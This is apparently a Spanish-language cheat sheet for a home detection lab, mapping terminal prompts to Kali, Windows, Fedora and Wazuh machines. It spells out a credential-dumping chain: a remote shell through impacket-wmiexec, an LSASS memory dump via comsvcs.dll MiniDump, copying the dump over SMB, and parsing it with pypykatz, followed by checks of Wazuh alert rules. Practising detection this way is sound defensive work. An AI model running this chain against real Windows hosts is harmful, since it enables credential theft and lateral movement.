# Chuleta de terminales del lab — dónde va cada comando

> Con 4 máquinas es fácil perderse. La regla: **mira el prompt de la ventana** y sabrás en qué máquina estás y qué puedes ejecutar ahí.

## Reconocer terminales por el prompt

| Prompt | Máquina | Rol |
|--------|---------|-----|
| `(kali㉿kali)-[~]$` | **Kali** | Atacante — aquí salen todos los comandos de ataque |
| `C:\Users\Administrador>` / `PS C:\...>` | **Windows** (DC-01 o WKS01) | Víctima / consola de administración |
| `~ via py v3.15.2` | **Fedora** (anfitrión) | Documentación, VirtualBox, verificación de alertas |
| `wazuh@wazuh-servidor:~$` | **Ubuntu** (WAZUH-SRV, manager) | Rara vez directo: acceso por SSH del anfitrión |

## La cadena de FASE 3 (dump de credenciales), paso a paso

| Paso | Terminal | Comando |
|------|----------|---------|
| 1. Shell remota en WKS01 | **Kali** | `impacket-wmiexec 'EMPRESA/serviciobackup:P@ss***@192.168.56.20'` |
| 2. Localizar lsass | **Kali, dentro de la shell `C:\>`** | `tasklist /fi "imagename eq lsass.exe"` → apuntar PID |
| 3. Volcar memoria de LSASS | **Kali, dentro de la shell `C:\>`** | `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID> C:\Windows\Temp\lsass.dmp full` |
| 4. Exfiltrar el dump | **Kali** (tras `exit`) | `smbclient //192.168.56.20/C$ -U serviciobackup` → `get \Windows\Temp\lsass.dmp` |
| 5. Parsear offline | **Kali** | `pip install pypykatz -q` → `pypykatz lsa minidump lsass.dmp` |
| 6. Verificar alertas | **Fedora** (el anfitrión / asistente) | consulta al manager: reglas 100007 (acceso a lsass) y 100008 (.dmp) |

> Truco mental: `wmiexec` entra en WKS01 "sin salir del coche de Kali" — la ventana no cambia, solo cambia de quién habla. Para volver al ataque puro: `exit`.

## Comandos de configuración (no de ataque) y su sitio

| Configuración | Dónde |
|---------------|-------|
| Reglas de firewall (`netsh advfirewall …`) | **Windows** (la máquina a abrir), PowerShell/CMD Administrador |
| Auditoría (`auditpol …`) | **Windows** (la máquina a auditar), elevado |
| Cambiar red de VM (`VBoxManage controlvm …`) | **Fedora** (anfitrión) |
| Reglas de Wazuh (`local_rules.xml`) | **Manager** — vía SSH desde Fedora |
